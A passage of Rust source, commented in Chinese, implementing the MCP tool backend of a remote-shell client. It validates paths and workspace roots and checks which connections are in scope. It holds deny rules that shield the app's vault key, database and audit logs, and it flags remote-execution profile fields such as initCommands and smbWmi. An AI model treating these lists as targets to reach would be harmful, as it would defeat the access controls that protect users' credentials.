//! MCP 服务端工具的后端实现。
//!
//! 所有动作都复用 Tauri 命令层抽出的 `*_impl`（`commands.rs` / `smb.rs` /
//! `server_mod.rs`）与 `AppRuntime` / `AppStore` 服务，不复制一套业务逻辑；
//! 授权（风险级别 / 工具白名单）已由 `jsh_mcp::server::JshMcpServer` 完成。
//!
//! 本模块只做：参数解析与校验（沿用 validate_param / validate_local_path 规范）、
//! 会话解析、以及需要“等待完成”的工具（run_command / 传输）的收敛逻辑。

use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

use jsh_core::{FileSystem, Protocol, SessionId};
use jsh_mcp::server::CallContext;
use jsh_protocol::Event;
use serde_json::{json, Value};

use crate::commands;
use crate::settings::AppSettings;
use crate::state::AppState;

/// 读取终端默认返回的末尾行数 / 上限。
const READ_TAIL_DEFAULT: usize = 200;
const READ_TAIL_MAX: usize = 2000;
/// read_file 默认 / 最大字节数。
const READ_FILE_DEFAULT: u64 = 256 * 1024;
const READ_FILE_MAX: u64 = 1024 * 1024;
/// write_file 最大字节数。
const WRITE_FILE_MAX: usize = 1024 * 1024;
/// run_command 默认 / 最大超时与输出上限。
const RUN_TIMEOUT_DEFAULT_MS: u64 = 30_000;
const RUN_TIMEOUT_MAX_MS: u64 = 120_000;
const RUN_OUTPUT_DEFAULT: usize = 64 * 1024;
const RUN_OUTPUT_MAX: usize = 256 * 1024;
/// 传输等待上限（普通上传/下载）。
const TRANSFER_TIMEOUT: Duration = Duration::from_secs(600);

static RUN_SEQ: AtomicU64 = AtomicU64::new(1);

fn arg_str(args: &Value, key: &str) -> Result<String, String> {
    args.get(key)
        .and_then(Value::as_str)
        .map(str::to_string)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| format!("缺少参数 {key}（非空字符串）"))
}

fn opt_str(args: &Value, key: &str) -> Option<String> {
    args.get(key)
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
}

fn arg_u64(args: &Value, key: &str) -> Result<u64, String> {
    args.get(key)
        .and_then(Value::as_u64)
        .ok_or_else(|| format!("缺少参数 {key}（非负整数）"))
}

fn opt_u64(args: &Value, key: &str) -> Option<u64> {
    args.get(key).and_then(Value::as_u64)
}

/// 路径 / id 类参数校验：非空、拒绝 CRLF 与 NUL（与 MCP 服务端既有规范一致）。
fn validate_param(value: &str, label: &str) -> Result<(), String> {
    if value.trim().is_empty() {
        return Err(format!("{label}不能为空"));
    }
    if value.contains('\r') || value.contains('\n') || value.as_bytes().contains(&0) {
        return Err(format!("{label}不能包含换行符或 NUL 字节"));
    }
    Ok(())
}

// ─── 本机文件访问策略 ───────────────────────────────────────────────────
//
// MCP 服务端默认只读，但“只读”不等于可以读整台机器：外部客户端只需要操作
// 用户当前的工作目录。策略分三层（从硬到软）：
// 1. 本应用自身数据目录（数据库、vault.key、MCP 审计）与全局审计日志目录：
//    任何授权级别都拒绝；
// 2. 默认只允许 MCP 工作目录内的路径（优先级从高到低）：
//    - `JSH_MCP_LOCAL_ROOT` 环境变量显式覆盖（支持平台路径列表分隔符）；
//    - MCP 客户端通过 `roots/list` 声明的 workspace 根目录（仅 stdio；经安全校验：
//      必须为已存在目录，拒绝 UNC/设备/verbatim 路径、盘符/文件系统根、主目录及其祖先、
//      安装目录与应用数据目录；安全通过后不再要求位于调用方 cwd 内）；
//    - 设置项 `mcpLocalRoot`（设置 → MCP → 本机文件工作目录）；
//    - 服务端启动/构造时捕获的调用方 cwd（仅当它不是安装目录/应用数据目录；
//      stdio 模式通常可用；HTTP 内置服务运行在 GUI 进程中，cwd 通常是安装目录，会被跳过）；
//    - 安全默认目录：系统临时目录下的 `JokerShell_TmpData`（Windows %TEMP%、Unix/macOS
//      临时目录；绝不回退到安装目录；若临时目录不可用再退回 `<用户主目录>/JokerShellMCP`）；
// 3. `--mcp-allow local-fs` 显式授权后才放开第 2 层，第 1 层仍生效。
//
// 说明：基于规范化后的绝对路径做前缀比较（Windows 不区分大小写），可解析
// 已存在路径的符号链接；对“不存在的目标”用最近已存在祖先规范化。硬链接、
// 8.3 短文件名等绕过手段不在本策略防护范围内（MCP 是同用户进程，见文档）。

/// 重解析点 / 符号链接判定：删除时只删条目本身，绝不递归进目标。
fn is_link_like_meta(meta: &std::fs::Metadata) -> bool {
    if meta.file_type().is_symlink() {
        return true;
    }
    #[cfg(windows)]
    {
        use std::os::windows::fs::MetadataExt;
        const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x400;
        meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0
    }
    #[cfg(not(windows))]
    {
        false
    }
}

/// 拒绝删除空路径、文件系统根 / 卷根（含解析符号链接后指向根的路径）。
fn is_dangerous_local_delete_path(path: &Path) -> bool {
    if path.as_os_str().is_empty() {
        return true;
    }
    // 没有任何普通路径组件（"/"、"C:\"、"C:"、UNC 共享根等）都不能删除。
    if !path
        .components()
        .any(|c| matches!(c, std::path::Component::Normal(_)))
    {
        return true;
    }
    let resolved = path.canonicalize().unwrap_or_else(|_| path.to_path_buf());
    if resolved.parent().is_none() || resolved.file_name().is_none() {
        return true;
    }
    if !resolved
        .components()
        .any(|c| matches!(c, std::path::Component::Normal(_)))
    {
        return true;
    }
    false
}

/// 本地安全递归删除：目录递归，符号链接 / junction 只删自身（不跟随目标）。
fn remove_local_path_safe(path: &Path) -> Result<(), String> {
    if is_dangerous_local_delete_path(path) {
        return Err(format!("拒绝删除文件系统根或危险路径: {}", path.display()));
    }
    let meta = std::fs::symlink_metadata(path).map_err(|e| format!("路径不存在或不可访问: {e}"))?;
    if meta.is_dir() && !is_link_like_meta(&meta) {
        let entries = std::fs::read_dir(path).map_err(|e| format!("读取目录失败: {e}"))?;
        for entry in entries {
            let entry = entry.map_err(|e| format!("读取目录项失败: {e}"))?;
            remove_local_path_safe(&entry.path())?;
        }
        std::fs::remove_dir(path).map_err(|e| format!("删除目录失败: {e}"))?;
    } else if std::fs::remove_file(path).is_err() {
        // junction / 目录链接在 Windows 上是目录：remove_dir 只移除链接本身。
        std::fs::remove_dir(path).map_err(|e| format!("删除失败: {e}"))?;
    }
    Ok(())
}

fn home_directory() -> Option<PathBuf> {
    std::env::var_os("USERPROFILE")
        .or_else(|| std::env::var_os("HOME"))
        .map(PathBuf::from)
        .filter(|p| !p.as_os_str().is_empty())
}

/// 是否为可执行文件安装目录（或其子目录）或应用数据/日志目录。
/// 这些目录绝不能作为 MCP 本机文件默认工作根，否则相对路径写入会污染安装目录。
fn is_install_or_protected_dir(path: &Path) -> bool {
    let cwd = std::env::current_dir().unwrap_or_default();
    let abs = policy_absolute_with_base(path, &cwd);
    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            let exe_dir = policy_absolute_with_base(dir, &cwd);
            if path_within(&abs, &exe_dir) {
                return true;
            }
            for sub in ["data", "logs"] {
                let protected = policy_absolute_with_base(&dir.join(sub), &cwd);
                if path_within(&abs, &protected) {
                    return true;
                }
            }
        }
    }
    false
}

/// 二次校验客户端 roots（与 `jsh_mcp::server` 侧保持同一保守策略，纵深防御）：
/// 必须是已存在目录，拒绝 UNC/设备/verbatim 路径、盘符/文件系统根、主目录及其祖先。
/// 通过安全校验的外部 workspace 根目录允许使用（不再限制在调用方 cwd 内）。
fn client_root_in_scope(root: &Path) -> bool {
    if !root.is_dir() || is_unc_or_device_local_path(root) || is_install_or_protected_dir(root) {
        return false;
    }
    let Ok(canon) = root.canonicalize() else {
        return false;
    };
    if !canon
        .components()
        .any(|c| matches!(c, Component::Normal(_)))
    {
        return false;
    }
    if let Some(home) = home_directory() {
        if let Ok(home_canon) = home.canonicalize() {
            // home 在 canon 内（canon == home 或 canon 是 home 的祖先）都拒绝。
            if path_within(&home_canon, &canon) {
                return false;
            }
        }
    }
    true
}

/// 路径是否包含 `..` 组件。MCP 本地路径与工作根目录拒绝该组件，
/// 避免不存在的目标在「最近已存在祖先」回退分支中保留 `..` 绕过前缀校验。
fn has_parent_dir_component(path: &Path) -> bool {
    path.components()
        .any(|c| matches!(c, Component::ParentDir))
}

/// 校验并准备一个可写的 MCP 工作根：必须是绝对路径、非 UNC/设备/根/安装目录/应用数据目录；
/// 若目录不存在则尝试创建（用于显式配置/default 工作目录）。
fn safe_workspace_root(path: &Path, create: bool) -> Option<PathBuf> {
    if !path.is_absolute()
        || path.as_os_str().is_empty()
        || has_parent_dir_component(path)
        || is_unc_or_device_local_path(path)
        || is_install_or_protected_dir(path)
    {
        return None;
    }
    let cwd = std::env::current_dir().unwrap_or_default();
    let abs = policy_absolute_with_base(path, &cwd);
    if !abs
        .components()
        .any(|c| matches!(c, Component::Normal(_)))
    {
        return None;
    }
    if create && std::fs::create_dir_all(&abs).is_err() {
        return None;
    }
    if !abs.is_dir() {
        return None;
    }
    if let Some(home) = home_directory() {
        if let Ok(home_canon) = home.canonicalize() {
            let abs_canon = abs.canonicalize().unwrap_or_else(|_| abs.clone());
            // 拒绝把用户主目录本身或其祖先作为工作根（避免相对路径写到 home 顶层），
            // 但允许 home 下的子目录。
            if path_within(&home_canon, &abs_canon) {
                return None;
            }
        }
    }
    Some(abs)
}

/// 默认安全工作目录：系统临时目录（Windows %TEMP% / Unix /tmp / macOS 用户临时目录）下的
/// `JokerShell_TmpData`，跨平台一致且不会污染安装目录。
fn default_mcp_workspace_root() -> PathBuf {
    std::env::temp_dir().join("JokerShell_TmpData")
}

fn home_mcp_workspace_root() -> PathBuf {
    let base = home_directory()
        .filter(|h| !is_install_or_protected_dir(h))
        .unwrap_or_else(|| std::env::temp_dir());
    base.join("JokerShellMCP")
}

/// 纯函数便于测试：按优先级解析本机文件工具默认工作根。
/// 1. `JSH_MCP_LOCAL_ROOT`（支持平台路径列表分隔符）
/// 2. MCP 客户端 `roots/list` 声明的 workspace 目录
/// 3. 设置项 `mcpLocalRoot`（Settings → MCP 本机文件工作目录）
/// 4. 调用方 cwd（仅当不是安装目录/应用数据目录时；stdio 模式通常可用）
/// 5. 安全默认目录：系统临时目录下的 `JokerShell_TmpData`（绝不回退到安装目录）
/// 6. 次选安全目录：`<用户主目录>/JokerShellMCP`（仅当临时目录不可用时）
fn local_work_roots_with(configured: Option<&str>, ctx: &CallContext) -> Vec<PathBuf> {
    if let Some(explicit) = std::env::var_os("JSH_MCP_LOCAL_ROOT")
        .filter(|v| !v.is_empty())
        .and_then(|v| v.into_string().ok())
    {
        let paths: Vec<PathBuf> = std::env::split_paths(&explicit)
            .filter(|p| !p.as_os_str().is_empty())
            .filter_map(|p| safe_workspace_root(&p, true))
            .collect();
        if !paths.is_empty() {
            return paths;
        }
    }
    let cwd_fallback = std::env::current_dir().unwrap_or_default();
    let roots: Vec<PathBuf> = ctx
        .local_roots
        .iter()
        .filter(|p| !p.as_os_str().is_empty())
        .filter(|p| client_root_in_scope(p))
        .map(|p| policy_absolute_with_base(p, &cwd_fallback))
        .collect();
    if !roots.is_empty() {
        return roots;
    }
    if let Some(configured) = configured.map(str::trim).filter(|s| !s.is_empty()) {
        if let Some(root) = safe_workspace_root(Path::new(configured), true) {
            return vec![root];
        }
    }
    if let Some(cwd) = ctx
        .caller_cwd
        .as_deref()
        .filter(|p| !p.as_os_str().is_empty())
    {
        if let Some(root) = safe_workspace_root(cwd, false) {
            return vec![root];
        }
    }
    let fallback = default_mcp_workspace_root();
    if let Some(root) = safe_workspace_root(&fallback, true) {
        return vec![root];
    }
    let home_fallback = home_mcp_workspace_root();
    if let Some(root) = safe_workspace_root(&home_fallback, true) {
        return vec![root];
    }
    let raw_temp = std::env::temp_dir();
    if let Some(root) = safe_workspace_root(&raw_temp, true) {
        return vec![root];
    }
    // 所有候选目录都未通过安全校验时宁可没有默认工作根（默认拒绝本机路径），
    // 也绝不无条件回退到可能位于安装目录/主目录的 temp_dir。
    Vec::new()
}

/// 结合当前设置解析 MCP 本机文件默认工作根。
fn local_work_roots(state: &AppState, ctx: &CallContext) -> Vec<PathBuf> {
    let configured = AppSettings::load(state.store.as_deref()).mcp_local_root;
    local_work_roots_with(Some(configured.as_str()), ctx)
}

/// 校验并规范化用户配置的 MCP 本机文件工作目录（设置项 `mcpLocalRoot`）。
/// 空字符串表示使用安全默认目录：系统临时目录下的 `JokerShell_TmpData`；非空必须是安全的绝对路径，
/// 拒绝 UNC/设备/verbatim、文件系统根、JokerShell 安装目录、应用数据目录（及其父子）、
/// 用户主目录及其祖先，以及已存在的文件路径。返回值保持用户输入的普通路径形态（不写入 `\\?\`）。
pub fn validate_mcp_local_root(raw: &str, data_dir: Option<&Path>) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(String::new());
    }
    if trimmed.contains(['\r', '\n']) || trimmed.as_bytes().contains(&0) {
        return Err("MCP 本机文件工作目录不能包含换行符或 NUL 字节".into());
    }
    let path = Path::new(trimmed);
    if !path.is_absolute() {
        return Err(
            "MCP 本机文件工作目录必须是绝对路径（例如 E:\\work）；留空使用默认目录".into(),
        );
    }
    if is_unc_or_device_local_path(path) {
        return Err("MCP 本机文件工作目录不能是 UNC/设备/verbatim 路径".into());
    }
    if has_parent_dir_component(path) {
        return Err("MCP 本机文件工作目录不能包含 .. 路径段，请填写规范绝对路径".into());
    }
    let cwd = std::env::current_dir().unwrap_or_default();
    let abs = policy_absolute_with_base(path, &cwd);
    if !abs
        .components()
        .any(|c| matches!(c, Component::Normal(_)))
    {
        return Err("MCP 本机文件工作目录不能是盘符/文件系统根目录".into());
    }
    if is_install_or_protected_dir(&abs) {
        return Err(
            "MCP 本机文件工作目录不能位于 JokerShell 安装目录（含其下 data/logs），请选择独立的项目目录"
                .into(),
        );
    }
    if let Some(data) = data_dir {
        let data_abs = policy_absolute_with_base(data, &cwd);
        if path_within(&abs, &data_abs) || path_within(&data_abs, &abs) {
            return Err(
                "MCP 本机文件工作目录不能是 JokerShell 数据目录，也不能是其父目录或子目录"
                    .into(),
            );
        }
    }
    if let Some(home) = home_directory() {
        if let Ok(home_canon) = home.canonicalize() {
            let abs_canon = abs.canonicalize().unwrap_or_else(|_| abs.clone());
            if path_within(&home_canon, &abs_canon) {
                return Err(
                    "MCP 本机文件工作目录不能是用户主目录或其上级目录（请使用子目录）".into(),
                );
            }
        }
    }
    if abs.exists() && !abs.is_dir() {
        return Err("MCP 本机文件工作目录必须是目录（当前路径是文件）".into());
    }
    Ok(trimmed.to_string())
}

/// 判断目录是否为 JokerShell 应用数据目录（防止安装版与便携版并存时漏拦工作目录下的 `data/`）。
fn is_jokershell_data_dir(dir: &Path) -> bool {
    ["jokershell.db", "vault.key", "layout.json", "known_hosts"]
        .iter()
        .any(|marker| dir.join(marker).exists())
}

/// 收集需要保护的 JokerShell 数据/日志目录（任何授权级别都拒绝）。
fn local_protected_paths(state: &AppState, roots: &[PathBuf]) -> Vec<PathBuf> {
    let mut protected = vec![state.data_dir.clone(), state.audit.dir().to_path_buf()];
    if let Ok(exe) = std::env::current_exe() {
        if let Some(exe_dir) = exe.parent() {
            protected.push(exe_dir.join("data"));
            protected.push(exe_dir.join("logs"));
        }
    }
    for root in roots {
        let root_data = root.join("data");
        if is_jokershell_data_dir(&root_data) {
            protected.push(root_data);
        }
    }
    protected
}

/// 第一个调用根目录（相对路径基准），已规范化。
fn primary_local_root(roots: &[PathBuf]) -> PathBuf {
    let fallback = std::env::current_dir().unwrap_or_default();
    roots
        .first()
        .map(|r| policy_absolute_with_base(r, &fallback))
        .unwrap_or(fallback)
}

/// 校验一次本机文件访问（读/写/列目录/传输源目标），返回用于实际文件操作的路径
/// （相对路径基于调用根目录解析，避免落到程序启动目录）。
fn check_local_path(state: &AppState, ctx: &CallContext, path: &str) -> Result<PathBuf, String> {
    let roots = local_work_roots(state, ctx);
    let protected = local_protected_paths(state, &roots);
    check_local_path_policy(
        Path::new(path),
        &protected,
        &roots,
        ctx.local_fs_unrestricted,
    )?;
    // 返回规范化后的路径（绝对路径解析符号链接；相对路径基于第一个 MCP 工作根），
    // 避免把未经规范化的原始字符串直接交给文件 API。
    let root = primary_local_root(&roots);
    Ok(policy_absolute_with_base(Path::new(path), &root))
}

/// 拒绝 UNC / 设备 / verbatim 本地路径（Windows）：
/// `\\server\share`、`//server/share`、`\\?\...`、`\\.\...`、`\??\...`。
/// 这些路径可借 `\\localhost\C$\...` 绕过前缀比较或触发设备访问。
#[cfg(windows)]
fn is_unc_or_device_local_path(path: &Path) -> bool {
    let text = path.to_string_lossy().replace('/', "\\");
    text.starts_with("\\\\") || text.starts_with("\\??\\")
}

#[cfg(not(windows))]
fn is_unc_or_device_local_path(_path: &Path) -> bool {
    false
}

/// 纯策略函数（可单测）：`path` 是否允许访问。
fn check_local_path_policy(
    path: &Path,
    protected: &[PathBuf],
    roots: &[PathBuf],
    unrestricted: bool,
) -> Result<(), String> {
    if is_unc_or_device_local_path(path) {
        return Err(format!(
            "拒绝访问 UNC/设备/verbatim 本地路径: {}（MCP 本机文件工具只允许普通本地路径）",
            path.display()
        ));
    }
    if has_parent_dir_component(path) {
        return Err(format!(
            "拒绝包含 .. 路径段的本地路径: {}（请使用规范绝对路径或工作目录内的相对路径）",
            path.display()
        ));
    }
    let fallback = std::env::current_dir().unwrap_or_default();
    let normalized_roots: Vec<PathBuf> = roots
        .iter()
        .map(|r| policy_absolute_with_base(r, &fallback))
        .collect();
    let base = normalized_roots.first().cloned().unwrap_or_else(|| fallback.clone());
    let abs = policy_absolute_with_base(path, &base);
    for dir in protected {
        // 受保护目录（data_dir / audit.dir）可能是相对路径：必须相对进程 cwd
        // 解析，不能借用第一个调用根目录（否则根目录不同会漏拦 data/vault.key）。
        if path_within(&abs, &policy_absolute_with_base(dir, &fallback)) {
            return Err(format!(
                "拒绝访问 JokerShell 自身数据/日志路径: {}（任何 MCP 授权级别都不可通过文件工具读取）",
                path.display()
            ));
        }
    }
    if !unrestricted && !normalized_roots.iter().any(|r| path_within(&abs, r)) {
        let roots_text = if normalized_roots.is_empty() {
            "（未确定调用目录）".to_string()
        } else {
            normalized_roots
                .iter()
                .map(|r| r.display().to_string())
                .collect::<Vec<_>>()
                .join("；")
        };
        return Err(format!(
            "路径 {} 不在 MCP 默认工作目录内（当前允许：{}）。可将文件放入该目录、在 设置→MCP 配置“本机文件工作目录”、让 MCP 客户端通过 roots/list 声明 workspace，或设置 JSH_MCP_LOCAL_ROOT；需要访问其它本机路径时，启动 --mcp-server 加 `--mcp-allow local-fs`（应用自身数据仍不可读写）。",
            path.display(),
            roots_text
        ));
    }
    Ok(())
}

/// Windows `canonicalize` 会返回 `\\?\C:\...` verbatim 形态；对盘符绝对路径剥离该前缀，
/// 保持普通 `C:\...` 形态便于展示、比较和下游 std::fs 调用（UNC 输入本身已被拒绝）。
fn strip_verbatim_drive_prefix(path: PathBuf) -> PathBuf {
    #[cfg(windows)]
    {
        if let Some(s) = path.to_str() {
            if let Some(rest) = s.strip_prefix(r"\\?\") {
                let b = rest.as_bytes();
                if b.len() >= 3
                    && b[0].is_ascii_alphabetic()
                    && b[1] == b':'
                    && (b[2] == b'\\' || b[2] == b'/')
                {
                    return PathBuf::from(rest);
                }
            }
        }
    }
    path
}

/// 规范化成绝对路径：已存在则 canonicalize；不存在则规范化最近已存在祖先再拼回。
fn policy_absolute_with_base(path: &Path, base: &Path) -> PathBuf {
    let path = if path.is_absolute() {
        path.to_path_buf()
    } else {
        base.join(path)
    };
    if let Ok(p) = path.canonicalize() {
        return strip_verbatim_drive_prefix(p);
    }
    let mut rest: Vec<std::ffi::OsString> = Vec::new();
    let mut cur = path;
    loop {
        if let Ok(base) = cur.canonicalize() {
            let mut out = strip_verbatim_drive_prefix(base);
            for part in rest.iter().rev() {
                out.push(part);
            }
            return out;
        }
        match (cur.file_name(), cur.parent()) {
            (Some(name), Some(parent)) => {
                rest.push(name.to_os_string());
                cur = parent.to_path_buf();
            }
            _ => {
                let mut out = strip_verbatim_drive_prefix(cur);
                for part in rest.iter().rev() {
                    out.push(part);
                }
                return out;
            }
        }
    }
}

/// 路径前缀判断：按组件边界比较，Windows 下不区分大小写。
fn path_within(child: &Path, root: &Path) -> bool {
    fn norm(p: &Path) -> String {
        let s = p
            .to_string_lossy()
            .replace('/', std::path::MAIN_SEPARATOR_STR);
        let trimmed = s.trim_end_matches(std::path::MAIN_SEPARATOR);
        // 保留文件系统根（"/" 或 "C:\"），否则根会被归一成空串而拒绝一切。
        let s = if trimmed.is_empty() || trimmed.ends_with(':') {
            format!("{trimmed}{}", std::path::MAIN_SEPARATOR)
        } else {
            trimmed.to_string()
        };
        if cfg!(windows) {
            s.to_lowercase()
        } else {
            s
        }
    }
    let c = norm(child);
    let r = norm(root);
    if r.is_empty() {
        return false;
    }
    if c == r {
        return true;
    }
    if r.ends_with(std::path::MAIN_SEPARATOR) {
        c.starts_with(&r)
    } else {
        c.starts_with(&format!("{r}{}", std::path::MAIN_SEPARATOR))
    }
}

fn parse_sid(raw: &str) -> Result<SessionId, String> {
    raw.parse::<u64>()
        .map(SessionId)
        .map_err(|_| format!("无效会话 id: {raw}（应为数字）"))
}

/// 解析可选的 `sid` 参数。
///
/// 关键：键存在但不是非空字符串时明确报错，绝不静默回退到活动会话。
/// 模型经常把 sid 写成数字（`{"sid": 42}`），旧实现会因此在**错误的会话**上执行。
fn optional_sid(args: &Value) -> Result<Option<String>, String> {
    match args.get("sid") {
        None | Some(Value::Null) => Ok(None),
        Some(Value::String(s)) if s.trim().is_empty() => Ok(None),
        Some(Value::String(s)) => Ok(Some(s.clone())),
        Some(other) => Err(format!("sid 必须是字符串（例如 \"42\"），收到: {other}")),
    }
}

fn session_profile_id(state: &AppState, sid: SessionId) -> Option<jsh_core::ProfileId> {
    if let Some(session) = state
        .runtime
        .sessions_snapshot()
        .into_iter()
        .find(|s| s.id == sid)
    {
        return Some(session.profile_id);
    }
    // FTP/SMB 会话句柄存放在独立会话表中，但其 profile_id 仍登记在 SessionManager
    // （connect_ftp/connect_smb 通过 begin_connect_with_tab 建立会话骨架）。
    if state.ftp_sessions.contains_key(&sid) || state.smb_sessions.contains_key(&sid) {
        return state.runtime.session_manager().profile_id(sid);
    }
    None
}

fn profile_of(state: &AppState, sid: SessionId) -> Option<jsh_core::ConnectionProfile> {
    let pid = session_profile_id(state, sid)?;
    state.store.as_ref().and_then(|st| st.profile(pid))
}

/// 会话展示名：连接名 > 标签标题 > 空串。
fn session_name(state: &AppState, sid: SessionId) -> String {
    if let Some(p) = profile_of(state, sid) {
        if !p.name.is_empty() {
            return p.name;
        }
    }
    state
        .runtime
        .sessions_snapshot()
        .into_iter()
        .find(|s| s.id == sid)
        .and_then(|s| state.runtime.session_manager().tab(s.tab_id))
        .map(|t| t.title)
        .unwrap_or_default()
}

/// 简单通配符匹配（支持 `*` 匹配任意长度字符，不区分大小写）。
fn wildcard_eq_ignore_case(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.to_lowercase().chars().collect();
    let t: Vec<char> = text.to_lowercase().chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let (mut star_p, mut star_t) = (None, 0usize);
    while ti < t.len() {
        if pi < p.len() && p[pi] == t[ti] {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_p = Some(pi);
            star_t = ti;
            pi += 1;
        } else if let Some(sp) = star_p {
            pi = sp + 1;
            star_t += 1;
            ti = star_t;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

fn has_scope_filter(ctx: &CallContext) -> bool {
    !ctx.allowed_tags.is_empty() || !ctx.allowed_hosts.is_empty()
}

fn format_scope_desc(ctx: &CallContext) -> String {
    let mut parts = Vec::new();
    if !ctx.allowed_tags.is_empty() {
        parts.push(format!("分组 {:?}", ctx.allowed_tags));
    }
    if !ctx.allowed_hosts.is_empty() {
        parts.push(format!("主机/别名 {:?}", ctx.allowed_hosts));
    }
    parts.join(" 或 ")
}

fn strip_prefix_ignore_ascii_case<'a>(text: &'a str, prefix: &str) -> Option<&'a str> {
    let head = text.get(..prefix.len())?;
    if head.eq_ignore_ascii_case(prefix) {
        text.get(prefix.len()..)
    } else {
        None
    }
}

fn host_matches_profile(pattern: &str, profile: &jsh_core::ConnectionProfile) -> bool {
    let pat = pattern.trim();
    if pat.is_empty() {
        return false;
    }
    let host = profile.host.trim();
    let host_port = format!("{}:{}", host, profile.port);
    let endpoint = profile.endpoint();
    wildcard_eq_ignore_case(pat, host)
        || wildcard_eq_ignore_case(pat, &host_port)
        || wildcard_eq_ignore_case(pat, &endpoint)
}

fn name_matches_profile(pattern: &str, profile: &jsh_core::ConnectionProfile) -> bool {
    let pat = pattern.trim();
    let name = profile.name.trim();
    !pat.is_empty() && !name.is_empty() && wildcard_eq_ignore_case(pat, name)
}

/// 判断连接是否命中 MCP 授权范围（标签/分组 或 IP/主机/别名，取并集；均为空时不限制）。
///
/// 主机范围匹配 `host` / `host:port` / endpoint（IPv6 同时匹配 `[host]:port`）。
/// `alias:<模式>` / `name:<模式>` 以及旧配置/UI 保留的裸连接名条目兼容匹配
/// `profile.name`（trim、大小写不敏感、`*` 通配）；`host:`/`ip:` 前缀只匹配主机。
/// 注意：显示名可被 Write 授权编辑，因此同时要求新增/编辑后的旧、新连接都在范围内；
/// 安全要求高时优先使用 host / tag 范围。
fn profile_matches_scope(
    profile: &jsh_core::ConnectionProfile,
    allowed_tags: &[String],
    allowed_hosts: &[String],
) -> bool {
    if allowed_tags.is_empty() && allowed_hosts.is_empty() {
        return true;
    }
    if !allowed_tags.is_empty() {
        if let Some(grp) = jsh_core::group_of(profile) {
            let g = grp.trim();
            if !g.is_empty() && allowed_tags.iter().any(|t| t.eq_ignore_ascii_case(g)) {
                return true;
            }
        }
        if allowed_tags.iter().any(|raw| {
            let t = raw.trim();
            let bare = strip_prefix_ignore_ascii_case(t, "tag:")
                .or_else(|| strip_prefix_ignore_ascii_case(t, "group:"))
                .unwrap_or(t)
                .trim();
            !bare.is_empty()
                && profile.tags.iter().any(|tag| {
                    let tag = strip_prefix_ignore_ascii_case(tag.trim(), "group:")
                        .unwrap_or(tag.trim())
                        .trim();
                    tag.eq_ignore_ascii_case(bare)
                })
        }) {
            return true;
        }
    }
    if !allowed_hosts.is_empty() {
        if allowed_hosts.iter().any(|raw| {
            let pat = raw.trim();
            if pat.is_empty() {
                return false;
            }
            if let Some(name) = strip_prefix_ignore_ascii_case(pat, "alias:")
                .or_else(|| strip_prefix_ignore_ascii_case(pat, "name:"))
            {
                return name_matches_profile(name, profile);
            }
            if let Some(host) = strip_prefix_ignore_ascii_case(pat, "host:")
                .or_else(|| strip_prefix_ignore_ascii_case(pat, "ip:"))
            {
                return host_matches_profile(host, profile);
            }
            // 裸条目兼容：主机/端口模式优先；同时保留旧版按连接显示名（别名）授权。
            host_matches_profile(pat, profile) || name_matches_profile(pat, profile)
        }) {
            return true;
        }
    }
    false
}

/// 校验连接 id 是否在允许的授权范围内。
fn check_profile_scope(
    state: &AppState,
    pid: jsh_core::ProfileId,
    ctx: &CallContext,
) -> Result<(), String> {
    if !has_scope_filter(ctx) {
        return Ok(());
    }
    let Some(p) = state.store.as_ref().and_then(|s| s.profile(pid)) else {
        return Err(format!("连接不存在: {}", pid.get()));
    };
    if !profile_matches_scope(&p, &ctx.allowed_tags, &ctx.allowed_hosts) {
        return Err(format!(
            "连接 {}（{}:{}，分组 {:?}）不在当前 MCP 授权范围（{}）内",
            p.name,
            p.host,
            p.port,
            jsh_core::group_of(&p),
            format_scope_desc(ctx)
        ));
    }
    Ok(())
}

/// 校验会话是否属于允许的授权范围。
fn check_session_scope(state: &AppState, sid: SessionId, ctx: &CallContext) -> Result<(), String> {
    if !has_scope_filter(ctx) {
        return Ok(());
    }
    let Some(p) = profile_of(state, sid) else {
        return Err(format!(
            "会话 {} 未绑定已授权范围（{}）内的连接",
            sid.get(),
            format_scope_desc(ctx)
        ));
    };
    if !profile_matches_scope(&p, &ctx.allowed_tags, &ctx.allowed_hosts) {
        return Err(format!(
            "会话 {}（连接 {}，{}:{}，分组 {:?}）不在当前 MCP 授权范围（{}）内",
            sid.get(),
            p.name,
            p.host,
            p.port,
            jsh_core::group_of(&p),
            format_scope_desc(ctx)
        ));
    }
    Ok(())
}

/// 危险配置项（隐藏命令执行 / 清理 / 代理 / 跳板 / 目标注册表修改）：
/// 未显式授予 `--mcp-allow dangerous` 时，MCP 只能以 Write 创建/编辑/连接
/// “纯普通”连接，防止借 profile 字段把 Write 升级为 Dangerous。
fn profile_dangerous_fields(p: &jsh_core::ConnectionProfile) -> Vec<&'static str> {
    let mut fields = Vec::new();
    if p.options.init_commands.iter().any(|c| !c.trim().is_empty()) {
        fields.push("initCommands");
    }
    if p.options.login_cleanup {
        fields.push("loginCleanup");
    }
    if jsh_core::wants_restricted_admin_auto_enable(p) {
        fields.push("autoEnableRestrictedAdmin");
    }
    if p.options.extra.get("smb_wmi").is_some_and(|v| v == "true") {
        fields.push("smbWmi");
    }
    if !p.options.jump_hosts.is_empty() {
        fields.push("jumpHosts");
    }
    if p.options.proxy.is_some() {
        fields.push("proxy");
    }
    fields
}

/// 新建/编辑连接的输入里是否携带危险配置项。
fn connection_dangerous_fields(conn: &commands::NewConnection) -> Vec<&'static str> {
    let mut fields = Vec::new();
    if conn.init_commands.iter().any(|c| !c.trim().is_empty()) {
        fields.push("initCommands");
    }
    if conn.login_cleanup {
        fields.push("loginCleanup");
    }
    if conn.auto_enable_restricted_admin {
        fields.push("autoEnableRestrictedAdmin");
    }
    if conn.smb_wmi {
        fields.push("smbWmi");
    }
    if !conn.jump_hosts.is_empty() {
        fields.push("jumpHosts");
    }
    if conn.proxy.is_some() {
        fields.push("proxy");
    }
